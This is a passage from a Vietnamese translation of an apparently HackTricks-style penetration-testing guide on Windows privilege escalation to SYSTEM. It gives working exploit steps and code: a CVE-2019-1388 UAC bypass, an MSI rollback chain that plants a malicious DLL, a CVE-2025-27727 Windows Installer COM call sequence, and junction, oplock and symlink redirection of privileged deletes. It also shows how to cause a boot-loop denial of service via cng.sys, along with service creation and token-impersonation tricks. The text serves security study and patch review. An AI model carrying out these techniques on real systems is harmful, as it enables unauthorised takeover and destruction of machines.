  Compare-Object -ReferenceObject $process -DifferenceObject $process2
}
```

## <span class="translation-source-anchor" id="stealing-passwords-from-processes"></span>Đánh cắp mật khẩu từ các quy trình

## <span class="translation-source-anchor" id="from-low-priv-user-to-ntauthority-system-cve-2019-1388--uac-bypass"></span>Từ người dùng ít đặc quyền lên NT\AUTHORITY SYSTEM (CVE-2019-1388) / Vượt qua UAC

Nếu có quyền truy cập vào giao diện đồ họa (qua bảng điều khiển hoặc RDP) và UAC được bật, thì ở một số phiên bản Microsoft Windows, người dùng không có đặc quyền có thể chạy một thiết bị đầu cuối hoặc bất kỳ quy trình nào khác dưới quyền "NT\AUTHORITY SYSTEM".

Điều này cho phép leo thang đặc quyền và đồng thời vượt qua UAC bằng cùng một lỗ hổng. Ngoài ra, không cần cài đặt gì và tệp nhị phân được sử dụng trong quá trình này đã được Microsoft ký và phát hành.

Một số hệ thống bị ảnh hưởng gồm:

```
SERVER
======

Windows 2008r2	7601	** link OPENED AS SYSTEM **
Windows 2012r2	9600	** link OPENED AS SYSTEM **
Windows 2016	14393	** link OPENED AS SYSTEM **
Windows 2019	17763	link NOT opened


WORKSTATION
===========

Windows 7 SP1	7601	** link OPENED AS SYSTEM **
Windows 8		9200	** link OPENED AS SYSTEM **
Windows 8.1		9600	** link OPENED AS SYSTEM **
Windows 10 1511	10240	** link OPENED AS SYSTEM **
Windows 10 1607	14393	** link OPENED AS SYSTEM **
Windows 10 1703	15063	link NOT opened
Windows 10 1709	16299	link NOT opened
```

Để khai thác lỗ hổng này, cần thực hiện các bước sau:

```
1) Right click on the HHUPD.EXE file and run it as Administrator.

2) When the UAC prompt appears, select "Show more details".

3) Click "Show publisher certificate information".

4) If the system is vulnerable, when clicking on the "Issued by" URL link, the default web browser may appear.

5) Wait for the site to load completely and select "Save as" to bring up an explorer.exe window.

6) In the address path of the explorer window, enter cmd.exe, powershell.exe or any other interactive process.

7) You now will have an "NT\AUTHORITY SYSTEM" command prompt.

8) Remember to cancel setup and the UAC prompt to return to your desktop.
```

Bạn có thể tìm thấy tất cả tệp và thông tin cần thiết trong kho lưu trữ GitHub sau:

https://github.com/jas502n/CVE-2019-1388<sup>[[35]](#references)</sup>

## <span class="translation-source-anchor" id="from-administrator-medium-to-high-integrity-level--uac-bypass"></span>Từ mức toàn vẹn Trung bình của Quản trị viên lên mức Cao / Vượt qua UAC

Đọc nội dung này để **tìm hiểu về các Mức toàn vẹn**:


{{#ref}}
integrity-levels.md
{{#endref}}

Sau đó, **đọc nội dung này để tìm hiểu về UAC và các cách vượt qua UAC:**


{{#ref}}
../authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="upload-directory-junctions-into-a-served-root"></span>Tải lên Junction thư mục vào thư mục gốc được phục vụ

Ứng dụng có thể tạo một thư mục con tải lên với đường dẫn có thể dự đoán được, ghi tên tệp do bên gọi cung cấp vào đó rồi xử lý tệp. Nếu người dùng ít đặc quyền có thể xóa rồi thay thế thư mục con đó bằng junction NTFS trước khi máy chủ ghi tệp, thao tác ghi có thể đi theo junction vào một thư mục được phục vụ qua web. Tập lệnh được đặt tại đó có thể chạy dưới danh tính của dịch vụ web nếu máy chủ thực thi loại tệp đó. Đây là một ranh giới ghi tùy ý phụ thuộc vào ứng dụng; chỉ riêng thư mục tải lên có quyền ghi hoặc một junction có sẵn không đủ để chứng minh điều đó.

Kiểm tra chính xác cách tạo đường dẫn và thời điểm thực hiện trong trình xử lý tải lên, quyền xóa/tạo thực tế của người dùng trên thư mục con, ACL hiệu lực của đích, liệu tiến trình ghi có đi theo các điểm phân tích lại hay không, và liệu máy chủ web có thực thi tệp trong thư mục đích hay không. Xác nhận riêng danh tính tiến trình của bên ghi tệp và máy chủ web. Việc kiểm kê thụ động có thể cho biết ACL thư mục và siêu dữ liệu điểm phân tích lại, nhưng không thể xác định hành vi của trình xử lý hoặc việc thay junction trong tương lai. Nếu mã được thực thi dưới một tài khoản dịch vụ, hãy kiểm tra **mã thông báo tiến trình thực tế** trước khi xem xét bất kỳ con đường đặc quyền mã thông báo riêng biệt nào.

## <span class="translation-source-anchor" id="wnf-triggered-privileged-scheduled-task-cleanup"></span>Dọn dẹp tác vụ đã lên lịch với đặc quyền cao được kích hoạt bởi WNF

Một tác vụ đã lên lịch từ chối chạy thủ công vẫn có thể để lộ một cơ chế kích hoạt không cần đặc quyền. Khi kiểm tra một tác vụ có đặc quyền, hãy xuất XML của tác vụ và kiểm tra **tất cả** trình kích hoạt cũng như DACL, principal và hành động của tác vụ. Cụ thể, `WnfStateChangeTrigger` chỉ định một trạng thái Windows Notification Facility (WNF); nếu trạng thái có thể bảo vệ đó cho phép người dùng hiện tại phát hành bản cập nhật, người dùng có thể gián tiếp khởi động tác vụ bằng danh tính đã cấu hình của tác vụ, bất chấp `<AllowStartOnDemand>false</AllowStartOnDemand>`<sup>[[43]](#references)</sup>

Ví dụ, tác vụ Recall `\Microsoft\Windows\WindowsAI\Recall\PolicyConfiguration` chạy với quyền SYSTEM, chấp nhận các bản cập nhật cho trạng thái WNF `7508BCA32C079E41` từ người dùng tiêu chuẩn, rồi kiểm tra `%LOCALAPPDATA%\CoreAIPlatform.00\UKP\{GUID}` ngay cả khi Recall bị tắt.<sup>[[43]](#references)</sup>

```powershell
schtasks /query /tn "<TASK>" /xml > task.xml
Select-String -Path .\task.xml -Pattern 'WnfStateChangeTrigger|StateName|UserId|ClassId|AllowStartOnDemand'
```

Để kiểm tra khả năng kích hoạt, hãy phân giải `ZwUpdateWnfStateData` từ `ntdll.dll`, gửi một bản cập nhật rỗng cho tên trạng thái dài tám byte và đối chiếu trạng thái trả về với dữ liệu lần chạy gần nhất của tác vụ hoặc hoạt động trong Procmon. Đầu dò rút gọn sau đây sử dụng chuỗi byte từ ví dụ tác vụ Recall; hãy thay thế bằng các byte được xuất cho tác vụ đang kiểm tra.<sup>[[43]](#references)</sup>

```c
#include <windows.h>
#include <winternl.h>
typedef NTSTATUS (WINAPI *UpdateWnf)(PVOID,PVOID,ULONG,PVOID,PVOID,PVOID,ULONG);
int main(void) {
    unsigned char stateName[8] = {0x75,0x08,0xBC,0xA3,0x2C,0x07,0x9e,0x41};
    HMODULE ntdll = LoadLibraryW(L"ntdll.dll");
    UpdateWnf update = (UpdateWnf)GetProcAddress(ntdll, "ZwUpdateWnfStateData");
    if (!update) return 1;
    return update(stateName, NULL, 0, NULL, NULL, NULL, 0) < 0;
}
```

### <span class="translation-source-anchor" id="turning-recursive-cleanup-into-privileged-deletion"></span>Biến việc dọn dẹp đệ quy thành hành động xóa có đặc quyền

Cơ chế hữu ích không chỉ là trình kích hoạt, mà còn là một quy trình dọn dẹp có đặc quyền chấp nhận thư mục do kẻ tấn công kiểm soát. Hãy lần theo thao tác từ bước liệt kê đến thay đổi cuối cùng: phát hiện hồ sơ/phiên, các thư mục con được chọn bằng ký tự đại diện, `SHCreateItemFromParsingName` và `IFileOperation::DeleteItem` là những dấu hiệu rõ ràng cho thấy một đường dẫn đã được kiểm tra trước đó sẽ được duyệt đệ quy về sau. Nếu các thư mục con không được mở tương đối với các handle thư mục đáng tin cậy và xác thực trước khi xóa, kẻ tấn công có thể thay đổi cách phân giải đường dẫn giữa lúc liệt kê và sử dụng.<sup>[[43]](#references)</sup>

Kết hợp trình kích hoạt WNF với cơ chế [thay thế bằng oplock, junction và liên kết tượng trưng của Object Manager](#from-folder-contents-delete-to-system-eop) được mô tả bên dưới: oplock tạm dừng trình dọn dẹp sau khi nó chọn thư mục con hợp lệ, trong khi thư mục cha có thể ghi bị thay thế, khiến thao tác xóa có đặc quyền tiếp tục lại phân giải đường dẫn qua `\RPC Control` đến mục tiêu được bảo vệ. Trong chuỗi khai thác Recall, điều này dẫn đến việc SYSTEM xóa `C:\Config.Msi`, điều cần thiết cho kỹ thuật khôi phục MSI đã được tài liệu hóa.<sup>[[31]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="nested-descendants-bypass-shallow-reparse-point-fixes"></span>Các thư mục con lồng nhau vượt qua những cách khắc phục reparse point sơ sài

Chỉ xác thực thư mục gốc do kẻ tấn công kiểm soát và thư mục con trực tiếp của nó không đảm bảo an toàn cho thao tác xóa đệ quy dựa trên đường dẫn. Giữ các đối tượng đã kiểm tra đó ở trạng thái hợp lệ và chuyển việc thay thế junction/oplock xuống một thư mục con bổ sung bên dưới chúng; `IFileOperation::DeleteItem` cuối cùng sẽ đến thư mục con chưa được xác thực và đi theo mục tiêu mới của nó. CVE-2026-20941 xuất phát chính xác từ kiểu sửa lỗi chưa đầy đủ này: sau khi bản vá Recall đầu tiên xác thực `UKP` và thư mục có tên dạng GUID nhưng vẫn giữ nguyên thao tác xóa đệ quy cũ.<sup>[[43]](#references)</sup>

Cách làm an toàn là mở **mọi thư mục con** tương đối với một handle thư mục đã đáng tin cậy, lấy và xác minh đường dẫn/đối tượng được phân giải cuối cùng, rồi áp dụng trạng thái xóa lên handle đã xác minh đó. Đừng xác thực một tiền tố rồi quay lại thao tác xóa đệ quy dựa trên đường dẫn. Khi rà soát bản vá, hãy kiểm tra cả các cấu trúc tại vị trí gọi thực tế: trong trường hợp này, việc kiểm tra lúc chạy `OBJECT_ATTRIBUTES` tại `NtCreateFile` cho thấy `RootDirectory` khác null và tên tương đối `{GUID}\\secure_file.lock`, qua đó bác bỏ kết quả giải mã ngược gây hiểu lầm, vốn cho rằng có một cơ chế `FILE_DELETE_ON_CLOSE` thứ hai.<sup>[[43]](#references)</sup>

## <span class="translation-source-anchor" id="from-arbitrary-folder-deletemoverename-to-system-eop"></span>Từ xóa/di chuyển/đổi tên thư mục tùy ý đến nâng quyền lên SYSTEM

Kỹ thuật được mô tả [**trong bài blog này**](https://www.zerodayinitiative.com/blog/2022/3/16/abusing-arbitrary-file-deletes-to-escalate-privilege-and-other-great-tricks) cùng với mã khai thác [**có tại đây**](https://github.com/thezdi/PoC/tree/main/FilesystemEoPs).<sup>[[31]](#references)[[32]](#references)</sup>

Cuộc tấn công về cơ bản lạm dụng tính năng khôi phục của Windows Installer để thay thế các tệp hợp pháp bằng tệp độc hại trong quá trình gỡ cài đặt. Để thực hiện việc này, kẻ tấn công cần tạo một **trình cài đặt MSI độc hại** dùng để chiếm quyền kiểm soát thư mục `C:\Config.Msi`, thư mục mà Windows Installer sẽ dùng sau đó để lưu các tệp khôi phục trong khi gỡ cài đặt những gói MSI khác; các tệp khôi phục này sẽ bị sửa đổi để chứa tải trọng độc hại.

### <span class="translation-source-anchor" id="windows-installer-com-cleanup-path-injection-cve-2025-27727"></span>Chèn đường dẫn dọn dẹp Windows Installer COM (CVE-2025-27727)

Một ứng dụng khách có đặc quyền thấp có thể truy cập dịch vụ `msiexec.exe` chạy với quyền SYSTEM thông qua đối tượng COM `CMsiConfigurationManager` (CLSID/IID `{000C101C-0000-0000-C000-000000000046}`). Kỹ thuật đảo ngược xác định các lệnh gọi `IMsiServer` liên quan là `MsiBeginTransactionW` tại độ lệch vtable `0xA0`, `SetEEUIDirectoryAndFilter` tại `0xC8` và `CleanupTempPackages` tại `0x50`. Các tên và độ lệch này được xác định bằng kỹ thuật đảo ngược và có thể khác nhau giữa các bản dựng.<sup>[[41]](#references)</sup>

Đối với người dùng không phải quản trị viên, `SetEEUIDirectoryAndFilter` chỉ mạo danh người gọi trong lúc mở đường dẫn được cung cấp với các cờ `DELETE`, `FILE_FLAG_BACKUP_SEMANTICS` và `FILE_FLAG_OPEN_REPARSE_POINT`. Điều này chứng minh rằng người gọi có thể xóa thư mục và tránh đi theo điểm phân tích lại, nhưng **không** gắn đối tượng tệp đã kiểm tra với hoạt động dọn dẹp về sau, cũng không chứng minh rằng Windows Installer đã tạo ra đối tượng đó.<sup>[[41]](#references)</sup>

Sau `MsiBeginTransactionW`, `SetEEUIDirectoryAndFilter` lên lịch đường dẫn dưới dạng thư mục bất kể đối số bộ lọc của người gọi là gì. Dịch vụ ghi một giá trị `REG_DWORD` có tên vào `HKLM\Software\Microsoft\Windows\CurrentVersion\Installer\TempPackages`: tên giá trị là đường dẫn do người gọi kiểm soát, còn dữ liệu `0x00000002` là cờ thư mục. Sau đó, `CleanupTempPackages(NULL, FALSE)` chuyển thẳng vào quy trình dọn dẹp. Tiến trình làm việc có đặc quyền cao liệt kê các giá trị đăng ký và chuyển các mục thư mục cho `FDeleteFolder` để xóa đệ quy mà không kiểm tra nguồn gốc đường dẫn. Nếu thao tác xóa thông thường thất bại, mã cũng gọi `LockdownPath`, xóa thuộc tính tệp rồi thử lại.<sup>[[41]](#references)</sup>

Trình tự gọi tối thiểu được khôi phục từ `msi.dll` là:<sup>[[41]](#references)</sup>

```c
CreateDirectoryW(L"C:\\Config.Msi", NULL);
HANDLE hDir = CreateFileW(L"C:\\Config.Msi",
    GENERIC_READ | WRITE_DAC | READ_CONTROL | DELETE,
    FILE_SHARE_READ, NULL, OPEN_EXISTING,
    FILE_FLAG_BACKUP_SEMANTICS, NULL);
CMsiConfigurationManager *server = CreateMsiServer();
server->MsiBeginTransactionW(L"PoC", 0, hWnd, &hTransaction);
server->SetEEUIDirectoryAndFilter(L"C:\\Config.Msi", 0);
server->CleanupTempPackages(NULL, FALSE);
```

Nguyên thủy hữu ích ở đây là tái sử dụng đường dẫn, chứ không phải chuyển hướng bằng junction. Đăng ký một `C:\Config.Msi` do kẻ tấn công tạo, xóa nó, rồi để Windows Installer tạo lại cùng đường dẫn đó về sau với dữ liệu khôi phục được bảo vệ. Quy trình dọn dẹp tin tưởng tên `TempPackages` đã cũ và xóa thư mục mới với quyền SYSTEM. Cách này vượt qua ranh giới bảo vệ dự kiến của `FILE_FLAG_OPEN_REPARSE_POINT` và biện pháp giảm thiểu tin cậy chuyển hướng, vì không cần điểm phân tích lại.<sup>[[41]](#references)</sup>

Nguyên thủy xóa này phù hợp với chuỗi khôi phục bên dưới: giữ lại bản ghi `Installer\Folders` riêng biệt, xóa `C:\Config.Msi` được bảo vệ, tạo lại thư mục với DACL NULL và giữ một handle được cấp quyền `WRITE_DAC` trước khi trình cài đặt siết chặt DACL. Handle được mở trước có thể khôi phục DACL dễ dãi bằng `NtSetSecurityObject`, sau đó có thể thay thế tệp `.rbs` được tạo ra trước khi quá trình khôi phục tiếp tục.<sup>[[41]](#references)</sup>

Microsoft đã khắc phục đường dẫn này bằng cách ngăn `CMsiTransaction::SetEEUIDirectoryAndFilter` gọi `ScheduleFileOrFolderDelete` khi bật cờ tính năng mới. Lệnh gọi COM vẫn có thể trả về thành công, nhưng sẽ không còn đưa đường dẫn do kẻ tấn công kiểm soát vào `TempPackages`. Hãy cài đặt các bản cập nhật bảo mật Windows tháng 4 năm 2025, thay vì dùng việc phương thức trả về thành công làm phép thử bản vá.<sup>[[41]](#references)[[42]](#references)</sup>

Kỹ thuật được tóm tắt như sau:

1. **Giai đoạn 1 – Chuẩn bị chiếm quyền (để trống `C:\Config.Msi`)**

- Bước 1: Cài đặt MSI
    - Tạo một `.msi` cài đặt một tệp vô hại (ví dụ: `dummy.txt`) vào thư mục có thể ghi (`TARGETDIR`).
    - Đánh dấu trình cài đặt là **"Tương thích với UAC"**, để **người dùng không phải quản trị viên** có thể chạy trình cài đặt.
    - Giữ một **tay nắm (handle)** mở tới tệp sau khi cài đặt.

- Bước 2: Bắt đầu gỡ cài đặt
    - Gỡ cài đặt chính `.msi` đó.
    - Quá trình gỡ cài đặt bắt đầu chuyển các tệp vào `C:\Config.Msi` và đổi tên chúng thành các tệp `.rbf` (bản sao lưu khôi phục).
    - **Thăm dò tay nắm tệp đang mở** bằng `GetFinalPathNameByHandle` để phát hiện khi tệp trở thành `C:\Config.Msi\<random>.rbf`.

- Bước 3: Đồng bộ hóa tùy chỉnh
    - `.msi` bao gồm một **hành động gỡ cài đặt tùy chỉnh (`SyncOnRbfWritten`)** để:
        - Báo hiệu khi `.rbf` đã được ghi.
        - Sau đó **chờ** một sự kiện khác trước khi tiếp tục gỡ cài đặt.

- Bước 4: Ngăn xóa `.rbf`
    - Khi nhận được tín hiệu, **mở tệp `.rbf`** mà không có `FILE_SHARE_DELETE` — điều này **ngăn tệp bị xóa**.
    - Sau đó **gửi tín hiệu phản hồi** để quá trình gỡ cài đặt có thể hoàn tất.
    - Windows Installer không thể xóa `.rbf`, và vì không thể xóa toàn bộ nội dung nên **`C:\Config.Msi` sẽ không bị xóa**.

- Bước 5: Xóa thủ công `.rbf`
    - Bạn (kẻ tấn công) xóa tệp `.rbf` theo cách thủ công.
    - Lúc này **`C:\Config.Msi` đã trống**, sẵn sàng bị chiếm quyền.

> Ở thời điểm này, **kích hoạt lỗ hổng xóa thư mục tùy ý ở cấp SYSTEM** để xóa `C:\Config.Msi`.

2. **Giai đoạn 2 – Thay thế các tập lệnh khôi phục bằng tập lệnh độc hại**

- Bước 6: Tạo lại `C:\Config.Msi` với ACL yếu
    - Tự tạo lại thư mục `C:\Config.Msi`.
    - Thiết lập **DACL yếu** (ví dụ: Everyone:F) và **giữ một handle mở** với `WRITE_DAC`.

- Bước 7: Chạy lại một lần cài đặt khác
    - Cài đặt lại `.msi` với:
        - `TARGETDIR`: Vị trí có thể ghi.
        - `ERROROUT`: Biến kích hoạt lỗi bắt buộc.
    - Lần cài đặt này sẽ được dùng để kích hoạt lại **quá trình khôi phục** , vốn đọc `.rbs` và `.rbf`.

- Bước 8: Theo dõi `.rbs`
    - Dùng `ReadDirectoryChangesW` để theo dõi `C:\Config.Msi` cho đến khi xuất hiện tệp `.rbs` mới.
    - Ghi lại tên tệp.

- Bước 9: Đồng bộ trước khi khôi phục
    - `.msi` chứa một **hành động cài đặt tùy chỉnh (`SyncBeforeRollback`)** có chức năng:
        - Phát tín hiệu sự kiện khi `.rbs` được tạo.
        - Sau đó **chờ** trước khi tiếp tục.

- Bước 10: Áp dụng lại ACL yếu
    - Sau khi nhận được sự kiện `.rbs created`:
        - Windows Installer **áp dụng lại ACL mạnh** cho `C:\Config.Msi`.
        - Nhưng vì bạn vẫn giữ một handle có `WRITE_DAC`, bạn có thể **áp dụng lại ACL yếu** .

> ACL **chỉ được thực thi khi mở handle**, vì vậy bạn vẫn có thể ghi vào thư mục.

- Bước 11: Đưa tệp `.rbs` và `.rbf` giả vào
    - Ghi đè tệp `.rbs` bằng một **tập lệnh khôi phục giả** chỉ thị Windows:
        - Khôi phục tệp `.rbf` của bạn (DLL độc hại) vào một **vị trí có đặc quyền** (ví dụ: `C:\Program Files\Common Files\microsoft shared\ink\HID.DLL`).
    - Đưa tệp `.rbf` giả của bạn, chứa **DLL payload độc hại ở cấp SYSTEM**, vào.

- Bước 12: Kích hoạt quá trình khôi phục
    - Phát tín hiệu sự kiện đồng bộ để trình cài đặt tiếp tục.
    - Một **hành động tùy chỉnh loại 19 (`ErrorOut`)** được cấu hình để **cố ý làm cho quá trình cài đặt thất bại** tại một thời điểm đã biết.
    - Điều này khiến **quá trình khôi phục bắt đầu**.

- Bước 13: SYSTEM cài đặt DLL của bạn
    - Trình cài đặt Windows:
        - Đọc tệp `.rbs` độc hại của bạn.
        - Sao chép DLL `.rbf` của bạn vào vị trí đích.
    - Giờ đây, bạn có **DLL độc hại nằm trong đường dẫn được SYSTEM tải**.

- Bước cuối: Thực thi mã SYSTEM
    - Chạy một **tệp nhị phân tự động nâng quyền** đáng tin cậy (ví dụ: `osk.exe`) để tải DLL mà bạn đã chiếm quyền.
    - **Bùm**: Mã của bạn được thực thi **với quyền SYSTEM**.


### <span class="translation-source-anchor" id="from-arbitrary-file-deletemoverename-to-system-eop"></span>Từ xóa/di chuyển/đổi tên tệp tùy ý đến nâng quyền lên SYSTEM

Kỹ thuật khôi phục MSI chính (ở phần trước) giả định rằng bạn có thể xóa **toàn bộ thư mục** (ví dụ: `C:\Config.Msi`). Nhưng nếu lỗ hổng của bạn chỉ cho phép **xóa tệp tùy ý** thì sao?

Bạn có thể khai thác **cơ chế nội bộ của NTFS**: mỗi thư mục đều có một luồng dữ liệu thay thế ẩn có tên:

```
C:\SomeFolder::$INDEX_ALLOCATION
```

Luồng này lưu trữ **siêu dữ liệu chỉ mục** của thư mục.

Vì vậy, nếu bạn **xóa luồng `::$INDEX_ALLOCATION`** của một thư mục, NTFS sẽ **xóa toàn bộ thư mục** khỏi hệ thống tệp.

Bạn có thể thực hiện việc này bằng các API xóa tệp tiêu chuẩn như:
```c
DeleteFileW(L"C:\\Config.Msi::$INDEX_ALLOCATION");
```

> Dù bạn đang gọi API xóa *tệp* , API này vẫn **xóa chính thư mục đó**.

### <span class="translation-source-anchor" id="from-folder-contents-delete-to-system-eop"></span>Từ xóa nội dung thư mục đến nâng quyền lên SYSTEM
Điều gì sẽ xảy ra nếu thao tác cơ bản của bạn không cho phép xóa các tệp/thư mục tùy ý, nhưng **lại cho phép xóa nội dung của một thư mục do kẻ tấn công kiểm soát**?

1. Bước 1: Tạo thư mục và tệp mồi nhử
- Tạo: `C:\temp\folder1`
- Bên trong thư mục đó: `C:\temp\folder1\file1.txt`

2. Bước 2: Đặt **oplock** trên `file1.txt`
- Oplock sẽ **tạm dừng quá trình thực thi** khi một tiến trình có đặc quyền cố xóa `file1.txt`.

```c
// pseudo-code
RequestOplock("C:\\temp\\folder1\\file1.txt");
WaitForDeleteToTriggerOplock();
```

3. Bước 3: Kích hoạt tiến trình SYSTEM (ví dụ: `SilentCleanup`)
- Tiến trình này quét các thư mục (ví dụ: `%TEMP%`) và cố xóa nội dung bên trong.
- Khi tiến trình đến `file1.txt`, **oplock được kích hoạt** và chuyển quyền điều khiển cho hàm callback của bạn.

4. Bước 4: Bên trong hàm callback của oplock – chuyển hướng thao tác xóa

- Tùy chọn A: Di chuyển `file1.txt` sang nơi khác
    - Thao tác này làm trống `folder1` mà không phá vỡ oplock.
    - Đừng xóa trực tiếp `file1.txt` — làm vậy sẽ giải phóng oplock quá sớm.

- Tùy chọn B: Chuyển `folder1` thành một **junction**:

```bash
# folder1 is now a junction to \RPC Control (non-filesystem namespace)
mklink /J C:\temp\folder1 \\?\GLOBALROOT\RPC Control
```

- Tùy chọn C: Tạo một **symlink** trong `\RPC Control`:
```bash
# Make file1.txt point to a sensitive folder stream
CreateSymlink("\\RPC Control\\file1.txt", "C:\\Config.Msi::$INDEX_ALLOCATION")
```

> Thao tác này nhắm đến luồng nội bộ NTFS lưu siêu dữ liệu thư mục — xóa luồng đó cũng sẽ xóa thư mục.

5. Bước 5: Giải phóng oplock
- Tiến trình SYSTEM tiếp tục và cố xóa `file1.txt`.
- Nhưng lúc này, do junction + symlink, thực chất tiến trình đang xóa:
```
C:\Config.Msi::$INDEX_ALLOCATION
```

**Kết quả**: `C:\Config.Msi` bị SYSTEM xóa.

### <span class="translation-source-anchor" id="from-arbitrary-folder-create-to-permanent-dos"></span>Từ khả năng tạo thư mục tùy ý đến DoS vĩnh viễn

Khai thác một nguyên thủy cho phép bạn **tạo thư mục tùy ý với tư cách SYSTEM/admin** — ngay cả khi **bạn không thể ghi tệp** hoặc **đặt quyền yếu**.

Tạo một **thư mục** (không phải tệp) có tên của một **trình điều khiển Windows quan trọng**, ví dụ:
```
C:\Windows\System32\cng.sys
```

- Đường dẫn này thường tương ứng với trình điều khiển chế độ kernel `cng.sys`.
- Nếu bạn **tạo sẵn nó dưới dạng thư mục**, Windows sẽ không tải được trình điều khiển thực khi khởi động.
- Sau đó, Windows cố tải `cng.sys` trong quá trình khởi động.
- Windows thấy thư mục, **không thể tìm ra trình điều khiển thực**, và **bị treo hoặc dừng khởi động**.
- **Không có phương án dự phòng** và **không thể khôi phục** nếu không có can thiệp từ bên ngoài (ví dụ: sửa lỗi khởi động hoặc truy cập đĩa).

### <span class="translation-source-anchor" id="from-privileged-logbackup-paths--om-symlinks-to-arbitrary-file-overwrite--boot-dos"></span>Từ đường dẫn nhật ký/sao lưu có đặc quyền + symlink OM đến ghi đè tệp tùy ý / DoS khi khởi động

Khi một **dịch vụ có đặc quyền** ghi nhật ký/xuất dữ liệu vào đường dẫn lấy từ **cấu hình có thể ghi**, hãy chuyển hướng đường dẫn đó bằng **symlink của Object Manager + điểm gắn kết NTFS** để biến thao tác ghi có đặc quyền thành ghi đè tùy ý (ngay cả **khi không có** SeCreateSymbolicLinkPrivilege).<sup>[[15]](#references)</sup>

**Yêu cầu**
- Tệp cấu hình lưu đường dẫn đích có thể bị kẻ tấn công ghi vào (ví dụ: `%ProgramData%\...\.ini`).
- Có khả năng tạo điểm gắn kết tới `\RPC Control` và liên kết tượng trưng tệp OM (James Forshaw [symboliclink-testing-tools](https://github.com/googleprojectzero/symboliclink-testing-tools)).<sup>[[16]](#references)[[17]](#references)</sup>
- Một thao tác đặc quyền ghi vào đường dẫn đó (nhật ký, xuất, báo cáo).

**Chuỗi ví dụ**
1. Đọc tệp cấu hình để tìm đích ghi nhật ký có đặc quyền, ví dụ `SMSLogFile=C:\users\iconics_user\AppData\Local\Temp\logs\log.txt` trong `C:\ProgramData\ICONICS\IcoSetup64.ini`.
2. Chuyển hướng đường dẫn mà không cần quyền quản trị:
```cmd
mkdir C:\users\iconics_user\AppData\Local\Temp\logs
CreateMountPoint C:\users\iconics_user\AppData\Local\Temp\logs \RPC Control
CreateSymlink "\\RPC Control\\log.txt" "\\??\\C:\\Windows\\System32\\cng.sys"
```
3. Chờ thành phần có đặc quyền ghi nhật ký (ví dụ: quản trị viên kích hoạt "gửi SMS thử nghiệm"). Lúc này, dữ liệu được ghi vào `C:\Windows\System32\cng.sys`.
4. Kiểm tra mục tiêu bị ghi đè (bằng trình phân tích hex/PE) để xác nhận dữ liệu bị hỏng; khởi động lại sẽ buộc Windows tải trình điều khiển theo đường dẫn đã bị can thiệp → **DoS vòng lặp khởi động**. Cách này cũng áp dụng cho mọi tệp được bảo vệ mà dịch vụ có đặc quyền sẽ mở để ghi.

> Thông thường, `cng.sys` được tải từ `C:\Windows\System32\drivers\cng.sys`, nhưng nếu có bản sao tại `C:\Windows\System32\cng.sys`, hệ thống có thể thử tải bản đó trước, khiến nó trở thành đích DoS đáng tin cậy cho dữ liệu bị hỏng.



## <span class="translation-source-anchor" id="from-high-integrity-to-system"></span>**Từ mức toàn vẹn cao lên SYSTEM**

### <span class="translation-source-anchor" id="new-service"></span>**Dịch vụ mới**

Nếu bạn đang chạy trong một tiến trình có mức toàn vẹn cao, **đường lên SYSTEM** có thể rất dễ dàng, chỉ cần **tạo và chạy một dịch vụ mới**:

```
sc create newservicename binPath= "C:\windows\system32\notepad.exe"
sc start newservicename
```

> [!TIP]
> Khi tạo tệp nhị phân của dịch vụ, hãy đảm bảo đó là một dịch vụ hợp lệ hoặc tệp nhị phân thực hiện nhanh các thao tác cần thiết, vì tiến trình sẽ bị tắt sau 20 giây nếu không phải dịch vụ hợp lệ.

### AlwaysInstallElevated

Từ một tiến trình có mức toàn vẹn cao, bạn có thể thử **bật các mục đăng ký AlwaysInstallElevated** rồi **cài đặt** một reverse shell bằng gói bọc _**.msi**_ .\
[Thông tin thêm về các khóa đăng ký liên quan và cách cài đặt gói _.msi_ tại đây.](#alwaysinstallelevated)

### <span class="translation-source-anchor" id="high--seimpersonate-privilege-to-system"></span>Từ mức toàn vẹn cao + đặc quyền SeImpersonate lên System

**Bạn có thể** [**tìm mã tại đây**](seimpersonate-from-high-to-system.md).

### <span class="translation-source-anchor" id="from-sedebug--seimpersonate-to-full-token-privileges"></span>Từ SeDebug + SeImpersonate đến đặc quyền toàn quyền của mã thông báo

Nếu bạn có các đặc quyền mã thông báo đó (có thể bạn sẽ thấy chúng trong một tiến trình vốn đã có mức toàn vẹn cao), bạn sẽ có thể **mở gần như mọi tiến trình** (trừ các tiến trình được bảo vệ) bằng đặc quyền SeDebug, **sao chép mã thông báo** của tiến trình rồi tạo một **tiến trình tùy ý với mã thông báo đó**.\
Khi sử dụng kỹ thuật này, thông thường **hãy chọn một tiến trình bất kỳ đang chạy với quyền SYSTEM và có đầy đủ đặc quyền mã thông báo** (_đúng vậy, bạn có thể tìm thấy các tiến trình SYSTEM không có đầy đủ đặc quyền mã thông báo_).\
**Bạn có thể tìm thấy một** [**ví dụ về mã thực thi kỹ thuật được đề xuất tại đây**](sedebug-+-seimpersonate-copy-token.md).

### <span class="translation-source-anchor" id="named-pipes"></span>**Đường ống được đặt tên**

Kỹ thuật này được meterpreter sử dụng để leo thang trong `getsystem`. Kỹ thuật này bao gồm **tạo một pipe, sau đó tạo/lạm dụng một dịch vụ để ghi vào pipe đó**. Sau đó, **máy chủ** đã tạo pipe bằng đặc quyền **`SeImpersonate`** sẽ có thể **mạo danh token** của máy khách pipe (dịch vụ), qua đó nhận được đặc quyền SYSTEM.\
Nếu bạn muốn [**tìm hiểu thêm về named pipe, hãy đọc nội dung này**](#named-pipe-client-impersonation).\
Nếu bạn muốn đọc ví dụ về [**cách chuyển từ mức toàn vẹn cao lên System bằng named pipe, hãy đọc nội dung này**](from-high-integrity-to-system-with-name-pipes.md).

### <span class="translation-source-anchor" id="dll-hijacking"></span>Chiếm quyền DLL

Nếu bạn có thể **chiếm quyền một DLL** được **nạp** bởi một **tiến trình** chạy với quyền **SYSTEM** , bạn sẽ có thể thực thi mã tùy ý với các quyền đó. Do đó, chiếm quyền DLL cũng hữu ích cho kiểu leo thang đặc quyền này; hơn nữa, việc này còn **dễ thực hiện hơn nhiều từ một tiến trình có mức toàn vẹn cao** , vì tiến trình đó sẽ có **quyền ghi** vào các thư mục được dùng để nạp DLL.\
**Bạn có thể** [**tìm hiểu thêm về chiếm quyền DLL tại đây**](dll-hijacking/index.html).

### <span class="translation-source-anchor" id="from-administrator-or-network-service-to-system"></span>**Từ Administrator hoặc Network Service lên System**

- [https://github.com/sailay1996/RpcSsImpersonator](https://github.com/sailay1996/RpcSsImpersonator)
